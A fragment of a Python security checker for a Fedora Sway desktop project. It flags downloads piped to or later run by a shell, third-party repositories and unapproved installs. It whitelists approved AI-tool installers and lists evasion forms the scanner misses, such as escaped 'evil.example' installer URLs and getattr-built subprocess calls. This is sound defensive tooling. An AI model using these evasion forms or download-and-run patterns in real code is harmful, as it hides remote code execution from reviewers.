def is_ci_pinned_pip(name, line):
    return (name.startswith(".github/workflows/") and name.endswith(".yml")
            and CI_PINNED_PIP.fullmatch(line) is not None)


def language_package_finding(name, toks):
    """`pip install https://…`, `npm install -g`, `cargo install`: packages that are not from Fedora."""
    names = base_names(toks)
    for index, word in enumerate(names):
        if word not in LANGUAGE_MANAGERS:
            continue
        rest = names[index + 1:]
        installs = ("install" in rest or (word == "go" and "get" in rest)
                    or (word in ("npm", "pnpm", "yarn") and any(r in rest for r in NPM_INSTALL_WORDS)))
        first = next((r for r in rest if not r.startswith("-")), "")
        if not installs or (word in COMMON_WORD_MANAGERS and first not in FIRST_WORD_INSTALL_MANAGERS[word]):
            continue
        if any(SOURCE_URL.search(t) for t in toks[index + 1:]):
            return "package installed from a URL"
        if word == "cargo":
            return "cargo install (crates are not Fedora packages)"
        if first in FIRST_WORD_INSTALL_MANAGERS.get(word, ()):
            return f"{word} {first} (packages outside the Fedora repositories)"
        if word in ("npm", "pnpm", "yarn") and any(r in ("-g", "--global") for r in rest):
            # The approved flow: AI tools the user chooses, always with --ignore-scripts and a user prefix.
            if name == MAINTENANCE and "--ignore-scripts" in rest and "--prefix" in rest:
                continue
            return "global npm install"
    return None


def flatpak_install_finding(name, toks):
    """`flatpak install https://x/app.flatpakref`, `flatpak install --from …`: an app from outside Flathub."""
    names = base_names(toks)
    if "flatpak" not in names:
        return None
    rest = toks[names.index("flatpak") + 1:]
    if "install" not in [t.lower() for t in rest]:
        return None
    for token in rest:
        lowered = token.lower()
        if not (REMOTE_URL.match(token) or lowered == "--from" or lowered.endswith((".flatpakref", ".flatpak"))):
            continue
        # The user's Steam install: `--from {FLATHUB}/appstream/{STEAM}.flatpakref` (the FLATHUB constant is
        # asserted in test_flathub_constants_still_carry_approved_literals); a literal URL is never approved.
        if name == MAINTENANCE and "FLATHUB" in toks and not REMOTE_URL.match(token):
            continue
        return "Flatpak installed from a URL or a file"
    return None


def repo_download_finding(line):
    """A download that ends up in the repository configuration (`/etc/yum.repos.d`, `*.repo`)."""
    if FETCH_WORD.search(line) and (REPO_DIR.search(line) or (REPO_FILE.search(line) and FILE_WRITE.search(line))):
        return "download written into the repository configuration"
    # No downloader needed: a `.repo` file or `/etc/yum.repos.d` written by `tee`, `cp`, `write_text`, `open(.., "w")`.
    if (REPO_DIR.search(line) or REPO_FILE.search(line)) and REPO_WRITE.search(line):
        return "repository definition written into the repository configuration"
    return None


def flatpak_remote_finding(name, toks):
    """`flatpak remote-add`: only the exact Flathub remote already used by the project is approved."""
    lowered = [t.lower() for t in toks]
    for index, word in enumerate(lowered):
        if word not in FLATPAK_REMOTE_VERBS:
            continue
        arguments = toks[index + 1:]
        allowed = APPROVED_FLATPAK_REMOTE.get(name, ())
        if word == "remote-add" and "flathub" in arguments and all(a in allowed for a in arguments):
            continue
        return "Flatpak remote outside the approved Flathub remote"
    return None


def is_code(name):
    return name.endswith(CODE_SUFFIXES) or name.startswith("bin/")


def arch_findings(name, line):
    """AGENTS.md rule 8: tools of other distributions only in the approved files and words."""
    approved_words = APPROVED_ARCH_CODE.get(name, ((), ()))[0]
    for match in ARCH_TOOL.finditer(line):
        if match.group(1).lower() not in approved_words:
            yield f"{match.group(1)!r} (code of another distribution outside the approved exceptions, rule 8)"


def arch_guard_finding(name, text):
    """An approved file must keep the distribution (or backend) detection that hides its code."""
    if name not in APPROVED_ARCH_CODE or not ARCH_TOOL.search(text):
        return None
    if any(marker in text for marker in APPROVED_ARCH_CODE[name][1]):
        return None
    return "code of another distribution without its distribution guard (rule 8)"


def line_findings(name, line):
    for snippet in APPROVED_SNIPPETS.get(name, ()):
        line = line.replace(snippet, " ")
    toks = tokens(line)
    language_toks = [] if is_ci_pinned_pip(name, line) else toks
    for word in WORD.findall(line):
        if word.lower() in SWAYFX_TOKENS:
            yield f"{word!r} (SwayFX)"
    for match in SWAYFX_VARIANT.finditer(line):
        yield f"{match.group(0)!r} (SwayFX)"
    for match in SWAYFX_COMMAND.finditer(line):
        yield f"{match.group(0)!r} (SwayFX)"
    for check in (package_url_install_finding(toks), flatpak_remote_finding(name, toks),
                  repository_source_finding(toks), language_package_finding(name, language_toks),
                  flatpak_install_finding(name, toks), repo_download_finding(line)):
        if check:
            yield check
    if is_code(name):
        yield from arch_findings(name, line)
    for token in toks:
        if is_copr_repo_id(token) and not approved(name, token):
            yield f"{token!r} (COPR/third-party repository id)"
    for literal in const_copr_literals(line):
        if not approved(name, literal):
            yield f"{literal!r} (COPR literal outside the approved exception)"
    finding = copr_activation_finding(name, toks)
    if finding:
        yield finding
    for pipe in (PIPE_TO_SHELL, PIPE_TO_SOURCE):
        match = pipe.search(line)
        if match and FETCH_WORD.search(line[:match.start()]):
            yield "download piped to a shell"
            break
    if SHELL_SUBSTITUTION.search(line):
        yield "download substituted into a shell"
    if DOWNLOAD_AND_RUN.search(line):
        yield "download executed by a shell"
    if name.endswith(".py") and PY_DOWNLOAD.search(line) and PY_RUN.search(line):
        yield "download executed from Python"
    if (OTHER_SYSTEM_COMPARISON.search(line) or OTHER_SYSTEM_NAME.search(line)
            or OTHER_SYSTEM_STYLED.search(line) or OTHER_SYSTEM_LIST.search(line)
            or OTHER_SYSTEM_ACTION.search(line)):
        yield "comparison with another system (AGENTS.md rule 9)"


def continues_on_next_line(line):
    """A shell line that ends in `&&`, `||` or a pipe goes on in the next one. A markdown table row (starts with
    `|`) and a YAML block header (`run: |`, `- |`) end in a pipe without continuing."""
    stripped = line.rstrip()
    if stripped.endswith(("&&", "||")):
        return True
    return (stripped.endswith("|") and not stripped.lstrip().startswith("|")
            and not stripped.endswith((": |", "- |")))


def logical_lines(text):
    """Join backslash continuations and lines ending in `&&`, `||` or `|`; findings point at the first line of
    each logical line."""
    joined = []
    buffer = ""
    start = 0
    for number, raw in enumerate(text.splitlines(), 1):
        if not buffer:
            start = number
        if raw.rstrip().endswith("\\"):
            buffer += raw.rstrip()[:-1] + " "
            continue
        buffer += raw
        if continues_on_next_line(raw):
            buffer += " "
            continue
        joined.append((start, buffer))
        buffer = ""
    if buffer:
        joined.append((start, buffer))
    return joined


def read_logical_lines(path):
    """Read the whole file: undecodable bytes are replaced, never skipped."""
    return logical_lines(path.read_text(encoding="utf-8", errors="replace"))


def python_download_findings(name, lines):
    """A Python download call followed within PY_WINDOW lines by an execution (`urlretrieve(u, f)` … `os.system(f)`)."""
    if not name.endswith(".py"):
        return
    for index, (number, line) in enumerate(lines):
        if not PY_DOWNLOAD.search(line):
            continue
        if any(PY_RUN.search(later) for _, later in lines[index:index + PY_WINDOW]):
            yield number, "download executed from Python"


def shell_words(line):
    """Words and operators (`&&`, `|`, `;`, `>`) of a shell line; an unbalanced quote falls back to a split."""
    lexer = shlex.shlex(line.replace("`", " "), posix=True, punctuation_chars=True)
    lexer.whitespace_split = True
    lexer.commenters = ""
    try:
        return list(lexer)
    except ValueError:
        return line.split()


def shell_segments(line):
    """The simple commands of a logical line, split at `&&`, `||`, `;`, `|`, `&` and parentheses."""
    segments, current = [], []
    for word in shell_words(line):
        if word and set(word) <= SHELL_PUNCTUATION:
            if current:
                segments.append(current)
            current = []
        else:
            current.append(word)
    if current:
        segments.append(current)
    return segments


def command_name(word):
    return word.rsplit("/", 1)[-1]


def url_file_name(url):
    """The file name that `wget URL` or `curl -O URL` saves under: the last path component, without the query."""
    rest = url.split("?", 1)[0].split("#", 1)[0].split("://", 1)[-1].rstrip("/")
    return rest.rsplit("/", 1)[-1] if "/" in rest else ""


def fetch_file_names(tool, args):
    """File names that curl, wget or aria2c write for these arguments: `-o f`, `--output f`, `-O f` (wget),
    `> f`, `-O`/`--remote-name` (the name of the URL) and wget/aria2c without options (the name of the URL)."""
    if "--spider" in args:
        return []
    names = []
    remote = False
    output_letter = "O" if tool == "wget" else "o"
    for index, arg in enumerate(args):
        following = args[index + 1] if index + 1 < len(args) else ""
        if arg in (">", ">>", "--output", "--output-document", "--out"):
            names.append(following)
        elif arg.startswith(("--output=", "--output-document=", "--out=")):
            names.append(arg.split("=", 1)[1])
        elif arg in ("--remote-name", "--remote-name-all"):
            remote = True
        elif arg.startswith("-") and not arg.startswith("--"):
            letters = arg[1:]
            if letters.endswith(output_letter):
                names.append(following)
            elif letters.endswith("O-"):
                names.append("-")  # `wget -qO- URL` writes to standard output
            if tool == "curl" and "O" in letters:
                remote = True
    urls = [arg for arg in args if REMOTE_URL.match(arg)]
    if (remote and tool == "curl") or (not names and tool in ("wget", "aria2c")):
        names += [file_name for file_name in map(url_file_name, urls) if file_name]
    return [n for n in names if n and n != "-" and not n.startswith(("/dev/", "&", "$("))]


def downloaded_names(line):
    """Files that the downloads of one logical line write (including `curl x | tee f`)."""
    names = []
    fetched = False
    for segment in shell_segments(line):
        commands = [command_name(word) for word in segment]
        tools = [i for i, word in enumerate(commands) if word in DOWNLOAD_TOOLS]
        if tools:
            fetched = True
            names += fetch_file_names(commands[tools[0]], segment[tools[0] + 1:])
        elif fetched and "tee" in commands[:2]:
            names += [word for word in segment[commands.index("tee") + 1:] if not word.startswith("-")]
    return names


def execution_pattern(file_name):
    """A command that runs this file: `bash f`, `sudo sh -e f`, `source f`, `. f`, `./f`, `/tmp/d/f`."""
    base = re.escape(file_name.rsplit("/", 1)[-1])
    target = rf"[\"']?(?:[^\s\"';&|]*/)?{base}[\"']?(?![\w./-])"
    return re.compile(rf"{COMMAND_START}{WRAPPER}(?:(?:{SHELL_CMD}\s+(?:-[\w-]+\s+)*|(?:source|\.)\s+){target}"
                      rf"|[\"']?[^\s\"';&|]*/{base}[\"']?(?![\w./-]))", re.IGNORECASE)


def is_run_in_later_lines(file_name, later_lines):
    """Does one of the following lines run the downloaded file without a checksum or signature check first?
    The documented install procedure (download, `sha256sum --check`, then run) is not a finding."""
    base = file_name.rsplit("/", 1)[-1]
    if not base:
        return False
    runner = execution_pattern(file_name)
    for text in later_lines:
        if VERIFY_COMMAND.search(text) and (base in text or VERIFY_FLAG.search(text)):
            return False
        if runner.search(text):
            return True
    return False


def variable_run_patterns(variable):
    """Ways to run the content of `$variable`: `eval "$x"`, `source "$x"`, `sh -c "$x"`, `sh <<< "$x"`,
    `echo "$x" | sh`."""
    reference = r"[\"']?\$\{?" + re.escape(variable) + r"\}?[\"']?(?!\w)"
    return (re.compile(rf"{COMMAND_START}(?:eval|source|\.)\s+{reference}", re.IGNORECASE),
            re.compile(rf"{COMMAND_START}{WRAPPER}{SHELL_CMD}\s+(?:-\w+\s+)*-\w*c\s+{reference}", re.IGNORECASE),
            re.compile(rf"{COMMAND_START}{WRAPPER}{SHELL_CMD}\s*<<<\s*{reference}", re.IGNORECASE),
            re.compile(rf"{COMMAND_START}(?:echo|printf)\s+{ARGS}*?{reference}{ARGS}*\|&?\s*{WRAPPER}[\"']?{SHELL_CMD}",
                       re.IGNORECASE))


def is_variable_run(variable, same_line_rest, later_lines):
    patterns = variable_run_patterns(variable)
    return any(pattern.search(text) for text in [same_line_rest, *later_lines] for pattern in patterns)


def third_party_clone_end(line):
    """Where the arguments of a `git clone` of a repository that is not the project's own end, else None."""
    for match in GIT_CLONE.finditer(line):
        for word in match.group("args").split():
            word = word.strip("\"'")
            if SOURCE_URL.search(word) or word.startswith("git@"):
                if re.sub(r"(?:\.git)?/?$", "", word) != OWN_REPOSITORY:
                    return match.end()
                break
    return None


def shell_flow_findings(lines):
    """Downloads whose result runs in a later logical line (`curl -o f u` … `bash f`; `x=$(curl u)` … `eval "$x"`;
    a third-party `git clone u` … `./install.sh`, also on the same line for the variable and clone forms)."""
    for index, (number, line) in enumerate(lines):
        later = [text for _, text in lines[index + 1:index + 1 + SHELL_WINDOW]]
        if FETCH_WORD.search(line):
            if any(is_run_in_later_lines(file_name, later) for file_name in downloaded_names(line)):
                yield number, "download executed by a shell in a later line"
            for match in ASSIGN_FETCH.finditer(line):
                if is_variable_run(match.group(1), line[match.end():], later):
                    yield number, "download stored in a variable and executed"
        clone_end = third_party_clone_end(line)
        if clone_end is not None and (CLONE_RUN.search(line, clone_end) or any(CLONE_RUN.search(t) for t in later)):
            yield number, "cloned third-party repository executed by a shell"


def findings(name):
    lines = read_logical_lines(ROOT / name)
    for number, line in lines:
        for item in line_findings(name, line):
            yield f"{name}:{number}: {item}"
    for number, item in python_download_findings(name, lines):
        yield f"{name}:{number}: {item}"
    for number, item in shell_flow_findings(lines):
        yield f"{name}:{number}: {item}"
    guard = arch_guard_finding(name, (ROOT / name).read_text(encoding="utf-8", errors="replace"))
    if guard:
        yield f"{name}: {guard}"


# AGENTS.md rule 1(e): the AI tools the user may choose to install, with their exact method and source.
# Adding or changing one needs the user's approval, written both here and in AGENTS.md.
APPROVED_AI_TOOLS = {
    "antigravity": ("bash", "https://antigravity.google/cli/install.sh"),
    "claude": ("bash", "https://claude.ai/install.sh"),
    "grok": ("bash", "https://x.ai/cli/install.sh"),
    "hermes": ("bash", "https://raw.githubusercontent.com/NousResearch/hermes-agent/main/scripts/install.sh"),
    "chatgpt": ("rpm", "https://persistent.oaistatic.com/codex-app-prod/linux/rpm/latest/chatgpt.<arch>.rpm"),
    "codex": ("npm", "@openai/codex"),
    "opencode": ("npm", "opencode-ai"),
    "pi": ("npm", "@earendil-works/pi-coding-agent"),
}
# The whole text of AGENTS.md rule 1, compared without line breaks: a tool or an exception added as prose, a
# table row or another bullet, or a condition reworded, is a finding. Changing it needs the user's approval.
APPROVED_RULE_1 = """
**Solo componentes oficiales.** Únicamente Sway y los repositorios oficiales de
Fedora. Prohibido SwayFX, forks, COPR o repositorios de terceros, descargas
externas y `curl | sh` (o equivalentes). Las únicas excepciones aprobadas por
el usuario son estas (lista única; la prueba y el resto del texto remiten a ella):
(a) COPR `jdxcode/mise` (mise no existe en Fedora oficial), solo por acción
explícita del usuario con aviso; (b) umu-launcher, solo por instalación fácil
iniciada por el usuario, con SHA256 fijado, nunca automática; (c) el test de
velocidad, solo al pulsarlo el usuario; (d) código futuro de Arch, solo
protegido por la detección de distribución (regla 8); (e) las instalaciones que
el usuario elige: el remoto Flatpak/Flathub de usuario, Flatpak y Steam
(`.flatpakref` construido con la constante `FLATHUB`), Proton-GE, la imagen de
la máquina virtual de Windows (`podman pull …@sha256:…`, fijada por digest en
`shell/modules/startmenu/windows_vm.py`) y las herramientas de IA de la lista
siguiente, cada una solo con el método oficial de su fabricante y la fuente que
aquí figuran (nombre · método · fuente):

- `antigravity` · `bash` · `https://antigravity.google/cli/install.sh`
- `claude` · `bash` · `https://claude.ai/install.sh`
- `grok` · `bash` · `https://x.ai/cli/install.sh`
- `hermes` · `bash` · `https://raw.githubusercontent.com/NousResearch/hermes-agent/main/scripts/install.sh`
- `chatgpt` · `rpm` · `https://persistent.oaistatic.com/codex-app-prod/linux/rpm/latest/chatgpt.<arch>.rpm`
- `codex` · `npm` · `@openai/codex`
- `opencode` · `npm` · `opencode-ai`
- `pi` · `npm` · `@earendil-works/pi-coding-agent`

`bash` es el instalador oficial descargado por HTTPS a un archivo temporal
privado y ejecutado con `/usr/bin/bash` como el usuario (nunca por tubería);
`rpm`, el paquete descargado e instalado con `dnf5`, ejecutado como root por
un programa fijo del repositorio lanzado con `sudo`, si `rpm -K` no falla y
confirma `signatures OK` (un RPM sin firma solo valida los resúmenes y se
rechaza). Esa comprobación no garantiza el origen: en uno firmado no se
comprueba qué clave concreta lo firmó. `npm` es `npm install -g` con `--ignore-scripts` y
`--prefix ~/.local` (instalar y actualizar). Todas piden confirmación antes de ejecutar o instalar
nada; los instaladores `bash` y el RPM muestran además el SHA-256 de lo
descargado (con `npm`, que descarga él mismo, se muestra el comando completo).
Ninguna se descarga ni se ejecuta al arrancar ni sin una acción del usuario.
Añadir una herramienta o cambiar su método o su URL exige la aprobación del
usuario.

(f) La ISO oficial de instalación de Fedora puede usarse como base de una ISO de
swayshell creada por el usuario en su propio equipo, a partir de un archivo que
el usuario descarga, tras comprobar la firma de Fedora y su suma SHA-256; el
proyecto ni la descarga ni publica ninguna ISO.
"""
# The command each one installs (AGENTS.md rule 1): its own name, except antigravity's.
APPROVED_AI_BINARIES = {**{name: name for name in APPROVED_AI_TOOLS}, "antigravity": "agy"}
AI_METHODS = {"script": "bash", "npm": "npm", "rpm": "rpm"}  # AI_TOOLS installer -> method named in AGENTS.md
AI_LIST_HEADER = "(nombre · método · fuente):"
AI_LIST_LINE = re.compile(r"\s*- `([^`]+)` · `([^`]+)` · `([^`]+)`")
LIST_ITEM = re.compile(r"\s*(?:[-*+]|\d+[.)])\s")

# Programs that download or run what was downloaded. The code naming one as a command is recorded, as written,
# per file and function, wherever it is run later; new or changed code is a finding until reviewed and added here.
# The list is closed: a name outside it is only seen by the program whitelists below.
PROCESS_NAMES = ("curl", "wget", "wget2", "aria2c", "npm", "bash", "rbash", "sh", "dash", "ash", "zsh", "ksh",
                 "mksh", "csh", "tcsh", "fish", "yash", "busybox", "pwsh",
                 # package runners: they download a package and run it
                 "npx", "pnpm", "pnpx", "yarn", "bun", "bunx", "uv", "uvx", "pipx", "deno", "corepack")
PROGRAM_CONSTANTS = frozenset(name.upper() for name in PROCESS_NAMES)  # `globals()["BASH"]` reads BASH too
PATH_CALLS = ("str", "Path", "fspath")  # they give the same program back
SHELL_CALLS = ("system", "popen", "getoutput", "getstatusoutput", "create_subprocess_shell")  # always a shell
# Ordinary words too: a bare call is os.system or os.popen only if imported from os (`popen` may stand for Popen).
OS_SHELL_CALLS = ("system", "popen")
# What `from os import *` and `from subprocess import *` bind, of what runs a program.
STAR_CALLS = {"os": OS_SHELL_CALLS,
              "subprocess": ("run", "Popen", "call", "check_call", "check_output", "getoutput", "getstatusoutput")}
# Calls that run their arguments or add them to an argument list (also every exec*, spawn* and posix_spawn*).
SINK_CALLS = ("run", "Popen", "popen", "call", "check_call", "check_output", "create_subprocess_exec", "append",
              "insert")
SINK_PREFIXES = ("exec", "spawn", "posix_spawn")
# The keywords that give those calls a program or its arguments (executable= is read in every call).
PROGRAM_KEYWORDS = ("args", "argv", "file", "path", "program")
# The subprocess calls that take Popen's arguments, and the position of shell= among them.
POPEN_CALLS = ("run", "Popen", "call", "check_call", "check_output")
SHELL_POSITION = 8
EXECUTABLE_POSITION = 2
APPROVED_PROCESS_REFERENCES = {
    # CURL, BASH and NPM themselves, plus the two COMPONENTS entries that install curl and npm from Fedora.
    (MAINTENANCE, "<module>"): (
        "CURL = '/usr/bin/curl'", "BASH = '/usr/bin/bash'", "NPM = '/usr/bin/npm'",
        "(NPM, 'npm', ('npm',))", "('npm',)", "(CURL, 'curl', ('curl',))", "('curl',)",
        # AI_TOOLS entries installed with npm: method names, not commands.
        "('codex', 'npm', '@openai/codex')", "('opencode', 'npm', 'opencode-ai')",
        "('pi', 'npm', '@earendil-works/pi-coding-agent')",
    ),
    (MAINTENANCE, "verified_umu_asset"): (  # rule 1b: SHA-256 pinned release asset
        ("[CURL, '-q', '-fsSL', '--proto', '=https', '--proto-redir', '=https', '--max-time', '120', "
         "'--max-filesize', '10485760', '--', f'{UMU_RELEASE_URL}/{filename}']"),
    ),
    (MAINTENANCE, "install_ai_script"): (  # rule 1e: shows and runs the confirmed script
        "[BASH, str(path)]", "[BASH, str(path)]",
    ),
    (MAINTENANCE, "execute_ai"): (  # rule 1e: npm lookup, npm install and the HTTPS download
        "npm = shutil.which('npm')",
        ("[npm, 'install', '-g', '--ignore-scripts', '--include=optional', '--prefix', "
         "str(Path.home() / '.local'), target]"),
        "[CURL, '-q', '-fsSL', '--proto', '=https', '--proto-redir', '=https', '--', target]",
    ),
    (MAINTENANCE, "ai_removal_command"): (
        "[npm, 'uninstall', '-g', '--ignore-scripts', '--prefix', str(Path.home() / '.local'), target]",
    ),
    (MAINTENANCE, "npm_binary"): ("found = shutil.which('npm') or ''",),  # only looks npm up
    (MAINTENANCE, "tool_update_steps"): (  # rule 1e: npm update of the installed AI tools
        "[npm, 'install', '-g', '--ignore-scripts', '--include=optional', '--prefix', prefix, f'{target}@latest']",
    ),
    # `**options` hides what subprocess receives: here the literal dict of stdin, stdout, timeout and check.
    ("shell/modules/startmenu/launch.py", "main"): (
        ("subprocess.run(launch_command(path, systemd_run, os.environ, window), stderr=subprocess.PIPE, "
         "env={**os.environ, 'LC_ALL': 'C'}, **options)"),
        "subprocess.run(launch_command(path, None, os.environ, window), stderr=subprocess.DEVNULL, **options)",
    ),
    ("shell/modules/startmenu/webicons.py", "<module>"): ("CURL = '/usr/bin/curl'",),
    # Defaults naming curl: the program `download` runs for favicons.
    ("shell/modules/startmenu/webicons.py", "cached_favicon"): (
        "url, *, curl=CURL, valid_url=None, directory=None, fetch=True",
    ),
    ("shell/modules/startmenu/webicons.py", "resolve_icons"): (
        "items, *, curl=CURL, valid_url=None, directory=None, fetch=True, page_only=()",
    ),
    ("shell/modules/startmenu/webicons.py", "download"): (  # favicons: data, never executed
        "[curl, '-q', '-fgsS', '--proto', '=https', '--max-time', '5', '--max-filesize', str(limit), '--', url]",
    ),
    ("shell/modules/startmenu/exe_handler.py", "main"): (  # the repository's own run-exe.sh
        "['/usr/bin/bash', str(RUN_EXE), str(path)]",
    ),
}
# Whitelist of every program path the Python code may write, in any string. Adding one is a reviewed change.
APPROVED_PROGRAM_PATHS = frozenset(
    # SIM905 would rewrite the split() literal into one huge list; the forbidden-words job
    # (.github/workflows/security.yml) only admits the multi-line literal form, so keep it.
    [f"/usr/bin/{name}" for name in """
        audacity bash blender brave brave-browser brave-browser-beta brave-browser-nightly brave-browser-stable brightnessctl
        btop bwrap chromium chromium-browser cp curl ddcutil dnf dnf5 env fastfetch ffmpeg find findmnt firewall-cmd flatpak foot
        fwupdmgr fzf gcc gdbus getenforce getsebool gh ghb gimp gio git google-chrome google-chrome-beta google-chrome-stable
        google-chrome-unstable gsettings icotool inkscape install journalctl jq kdenlive krita lsblk lspci lutris
        make makepkg matchpathcon mise mkdir mount mv nmcli node notify-send npm nvim obs paccache pacman pacman-conf pactl paru
        pip3 pkexec podman python3 restorecon rg rm rmdir rpm sdl-freerdp sdl-freerdp3 sealert semanage sestatus setenforce setsebool ss stat sudo sudoedit swaymsg systemctl systemd-run
        thunar timedatectl top udevadm udisksctl ufw umu-run update-desktop-database wg wrestool xdg-mime xdg-open
        xdg-settings xdg-terminal-exec xfconf-query xfreerdp xfreerdp3 yay""".split()]  # noqa: SIM905
    + [f"/usr/sbin/{name}" for name in ("firewall-cmd", "getenforce", "getsebool", "matchpathcon", "restorecon", "semanage", "sestatus", "setenforce", "setsebool", "ss", "sshd", "ufw")]
    + [f"/bin/{name}" for name in ("firewall-cmd", "gdbus", "systemctl", "ufw")]
    + [f"/sbin/{name}" for name in ("firewall-cmd", "ufw")]
    + ["/usr/local/bin/umu-run"])
APPROVED_PATH_TEMPLATES = {(MAINTENANCE, "/usr/bin/{}")}  # the web apps of Fedora packages in COMPONENTS
# A path under bin, sbin or libexec inside any string; `~/.local/bin/…` is not one (a word comes before it).
PROGRAM_PATH = re.compile(r"(?<![\w.~-])/(?:(?:usr/)?(?:local/)?s?bin|usr/libexec)/[\w.+{}-]*")
# The programs `which()` may look up anywhere, and the reviewed places where it receives something else.
APPROVED_WHICH = ("btop", "git", "magick", "mise", "npm", "qs", "quickshell", "rsvg-convert", "sway", "swaymsg",
                  "systemctl", "systemd-run")
APPROVED_DYNAMIC_WHICH = {
    (MAINTENANCE, "ai_status"): ("shutil.which(binary)",),  # the approved AI tools
    (MAINTENANCE, "ai_open_check"): ("shutil.which(binary)",),
    ("lib/swayshell/wallpapers.py", "executable"): ("shutil.which(name)",),
    ("lib/swayshell/system_information.py", "package_installed"): ("shutil.which(tool)",),  # pacman or rpm
}
RUN_CALLS = ("run", "Popen", "call", "check_call", "check_output", "getoutput", "getstatusoutput")
OS_PROGRAM_CALL = re.compile(r"(?:exec[lv]p?e?|spawn[lv]p?e?|posix_spawnp?)")
# Tables that name download or shell programs: reading one gets the program without writing its name, so every
# mention is recorded, per file and function, except membership tests (`x in COMPONENTS`).
PROGRAM_HOLDERS = ("AI_TOOLS", "COMPONENTS", "CORE_PACKAGES")
APPROVED_HOLDER_READS = {
    (MAINTENANCE, "capabilities"): ("for name in AI_TOOLS",),
    (MAINTENANCE, "component_command"): ("_binary, _, packages = COMPONENTS[component]",),
    (MAINTENANCE, "component_available"): ("binary, _, packages = COMPONENTS[component]",),
    (MAINTENANCE, "install_umu_rpm"): ("COMPONENTS['umu'][1]",),
    (MAINTENANCE, "install_umu_zipapp"): ("COMPONENTS['umu'][1]",),
    (MAINTENANCE, "ensure_component"): ("COMPONENTS[component][1]",),
    (MAINTENANCE, "removable_tools"): ("CORE_PACKAGES",),
    (MAINTENANCE, "ai_status"): ("binary, installer, _ = AI_TOOLS[name]",),
    (MAINTENANCE, "execute_ai"): ("_, installer, target = AI_TOOLS[name]",),
    (MAINTENANCE, "ai_removal_command"): ("entry = AI_TOOLS.get(name)",),
    (MAINTENANCE, "execute_ai_removal"): ("entry = AI_TOOLS.get(name)",),
    (MAINTENANCE, "ai_open_check"): ("entry = AI_TOOLS.get(name)",),
    (MAINTENANCE, "tool_update_steps"): ("for name, tool_bin, installer, target in AI_TOOLS.items()",),
    (MAINTENANCE, "removal_inventory"): ("for name in AI_TOOLS",),
    (MAINTENANCE, "execute"): ("COMPONENTS[value][1]",),
    (MAINTENANCE, "dispatch"): ("AI_TOOLS[value][1]",),
}
# (as AGENTS.md states it, as the docstring of unapproved_programs states it, code that goes unseen).
# Examples, not exhaustive: a static detector always has one more form it does not see.
WHITELIST_LIMITS = (
    (('el argv o el programa escrito como otra expresión (envuelto en una llamada, cortado, repetido, indexado, en '
      'una comprensión, desempaquetado o a la derecha de una concatenación, de la que solo se lee el lado '
      'izquierdo): `subprocess.run(list(["evil", u]))`, `subprocess.run(["evil", u][:])`, '
      '`subprocess.run(["evil"] * 1)`, `subprocess.run([["evil"][0], u])`, '
      '`subprocess.run([x for x in ("evil", u)])`, `subprocess.run(*[["evil", u]])`, '
      '`subprocess.run([] + ["evil"])`.'),
     ('an argv or program written as another expression (wrapped in a call, sliced, repeated, indexed, in a '
      'comprehension, unpacked or on the right of a concatenation, of which only the left side is read): '
      '`subprocess.run(list(["evil", u]))`, `subprocess.run(["evil", u][:])`, `subprocess.run(["evil"] * 1)`, '
      '`subprocess.run([["evil"][0], u])`, `subprocess.run([x for x in ("evil", u)])`, '
      '`subprocess.run(*[["evil", u]])`, `subprocess.run([] + ["evil"])`.'),
     ('subprocess.run(list(["evil", u]))', 'subprocess.run(["evil", u][:])', 'subprocess.run(["evil"] * 1)',
      'subprocess.run([["evil"][0], u])', 'subprocess.run([x for x in ("evil", u)])',
      'subprocess.run(*[["evil", u]])', 'subprocess.run([] + ["evil"])')),
    (('una función o un módulo obtenidos por su nombre escrito, sin asignarlos: `getattr(os, "system")(line)`, '
      '`getattr(subprocess, "run")(["evil"])`, `getattr(shutil, "which")("evil")`, '
      '`__import__("subprocess").run(["evil"])` o `which("evil")` tras `from shutil import *`.'),
     ('a function or module obtained by its written name, without assigning it: `getattr(os, "system")(line)`, '
      '`getattr(subprocess, "run")(["evil"])`, `getattr(shutil, "which")("evil")`, '
      '`__import__("subprocess").run(["evil"])` or `which("evil")` after `from shutil import *`.'),
     ('getattr(os, "system")(line)', 'getattr(subprocess, "run")(["evil"])', 'getattr(shutil, "which")("evil")',
      '__import__("subprocess").run(["evil"])', 'from shutil import *\nwhich("evil")')),
    (('una tabla nueva de módulo ligada sin `=` ni `:=`, que no se exige en `PROGRAM_HOLDERS`: '
      '`for T in ({"a": "npm"},):`.'),
     ('a new module table bound without `=` or `:=`, which PROGRAM_HOLDERS is not required to list: '
      '`for T in ({"a": "npm"},):`.'),
     ('for T in ({"a": "npm"},):\n    subprocess.run([T["a"], u])',)),
    ((r'una URL con la extensión escrita con escapes de cadena: `"https://evil.example/i.\x73h"`, '
      r'`"https://evil.example/i\u002esh"`.'),
     (r'a URL with its extension written with string escapes: `"https://evil.example/i.\x73h"`, '
      r'`"https://evil.example/i\u002esh"`.'),
     (r'u = "https://evil.example/i.\x73h"', r'u = "https://evil.example/i\u002esh"')),
    (('una ruta precedida sin separación por una letra, un número, `_`, `.`, `~` o `-`, como la pegada a su '
      'opción: `"-x/usr/bin/evil"`.'),
     ('a path right after a letter, a digit, `_`, `.`, `~` or `-`, such as one stuck to its option: '
      '`"-x/usr/bin/evil"`.'),
     ('subprocess.run(argv + ["-x/usr/bin/evil"])',)),
    (('un argv guardado en una variable antes de ejecutarlo, si su programa está fuera de la lista cerrada y no '
      'lleva ruta o la lleva fuera de los directorios citados: `argv = ["/opt/evil", u]`.'),
     ('an argv stored in a variable before it runs, when its program is outside the closed list and has no path '
      'or one outside the directories of PROGRAM_PATH: `argv = ["/opt/evil", u]`.'),
     ('argv = ["/opt/evil", u]\nsubprocess.run(argv)',)),
)
URL_START = re.compile(r"(?:https?|ftps?)://", re.IGNORECASE)
# Ways to write the `:` and the `/` of a scheme so that `://` never appears: a character class (`[/]`, as in a
# regular expression, which also hides `https:[/][/]host`) and a backslash before the slash (`\/`, as JSON or a
# JavaScript string does). The detectors read the line with them turned back into the plain character.
DISGUISED_URL_CHARACTER = re.compile(r"\[([:/])\]|\\(?=/)")


def undisguised(line):
    """The line with `[/]`, `[:]` and `\\/` written as the plain `/` and `:` they stand for."""
    return DISGUISED_URL_CHARACTER.sub(lambda match: match.group(1) or "", line)


URL_DELIMITERS = "\"'`<>}"  # besides whitespace and an unpaired `)`; an unpaired `}` closes what holds the URL
INSTALLER_NAMES = r"\.(?:sh|bash|rpm|deb|py|run|ps1|appimage)"
# An extension ends before any non-word character, a variable or the end, unless the name goes on to another one.
EXTENSION_END = r"(?!\w|\.\d*[A-Za-z])"
